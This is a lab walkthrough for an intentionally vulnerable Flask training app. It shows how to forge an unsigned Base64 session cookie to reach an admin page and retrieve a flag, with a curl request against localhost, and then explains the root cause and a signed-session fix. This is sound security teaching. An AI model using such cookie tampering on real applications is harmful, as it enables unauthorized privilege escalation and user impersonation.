# Role Model — Walkthrough

| | |
|---|---|
| **Vulnerability** | Unsigned client-side session cookie / role tampering |
| **App** | [`vuln-apps/role-model/app/`](../app/) |
| **Stack** | Python, Flask, Gunicorn, Docker |

## Running locally

```bash
cd vuln-apps/role-model/app
docker build -t ivwa-role-model .
docker run --rm -p 127.0.0.1:10001:10000 -e FLAG='IVWA{demo}' ivwa-role-model
```

Open <http://localhost:10001>. The flag is supplied at runtime through the `FLAG` environment variable; `IVWA{demo}` is only a placeholder.

## The vulnerability

After login, the app stores the username and role in a cookie named `session`:

```python
def make_cookie(username, role):
    raw = f"{username}|{role}".encode()
    return base64.b64encode(raw).decode()
```

The cookie is only Base64-encoded. It has no signature, no Message Authentication Code, and no server-side session backing it. On every request the app decodes the cookie and trusts the role claim inside it.

## Exploit steps

1. Open <http://localhost:10001> and sign in with the staff account shown on the login page: `alice` / `alice`.
2. Inspect the cookie in the browser developer tools. The server sets:

   ```text
   session=YWxpY2V8dXNlcg==
   ```

3. Base64-decode the value:

   ```text
   YWxpY2V8dXNlcg==  ->  alice|user
   ```

4. Change the role from `user` to `admin` and encode it again:

   ```text
   alice|admin  ->  YWxpY2V8YWRtaW4=
   ```

5. Replace the `session` cookie with `YWxpY2V8YWRtaW4=` and request `/admin`.

   ```bash
   curl -b 'session=YWxpY2V8YWRtaW4=' http://localhost:10001/admin
   ```

The admin console now renders the flag.

## Root cause

Client-controlled data is being used as an authorization decision. Base64 is an encoding, not an integrity control: anyone can produce a new value. The server has no way to tell a cookie it issued from one an attacker edited.

The username is also trusted without being looked up, so the same flaw would let an attacker impersonate any user, not just change a role.

## How to fix it

Keep the authorization decision on the server and store only an opaque session identifier (or a properly signed session) in the cookie. Flask's signed session cookie is a suitable minimal replacement, provided a strong secret key is used:

```python
import os
from flask import Flask, session, redirect, url_for, abort

app = Flask(__name__)
app.secret_key = os.environ["SECRET_KEY"]

@app.post("/login")
def login():
    # ... verify credentials with a password hash first ...
    session.clear()
    session["user_id"] = username
    return redirect(url_for("console"))

@app.get("/admin")
def admin():
    user_id = session.get("user_id")
    user = USERS.get(user_id)

    if user is None:
        return redirect(url_for("index"))
    if user["role"] != "admin":
        abort(403)

    return render_template("index.html", page="admin", flag=load_flag())
```

Additional hardening:

- Give each user a `role` on the server instead of deriving it from a cookie.
- Set session cookies with `HttpOnly`, `Secure` (behind HTTPS), and `SameSite=Lax` or `Strict`.
- Use a high-entropy `SECRET_KEY`; never commit it or use a default value in production.
- Hash passwords with a slow KDF such as Argon2, scrypt, or bcrypt.
- Rotate the session identifier after login and logout.

## Design notes

- `alice` / `alice` is the only seeded account and is intentionally weak for the exercise.
- `/admin` is not linked from the console; it has to be requested directly.
- The flag is written to `/flag.txt` from the `FLAG` environment variable at container start and is not present in the image or this repository.
- Documentation sits outside `app/`, so the Docker build context does not include this walkthrough.
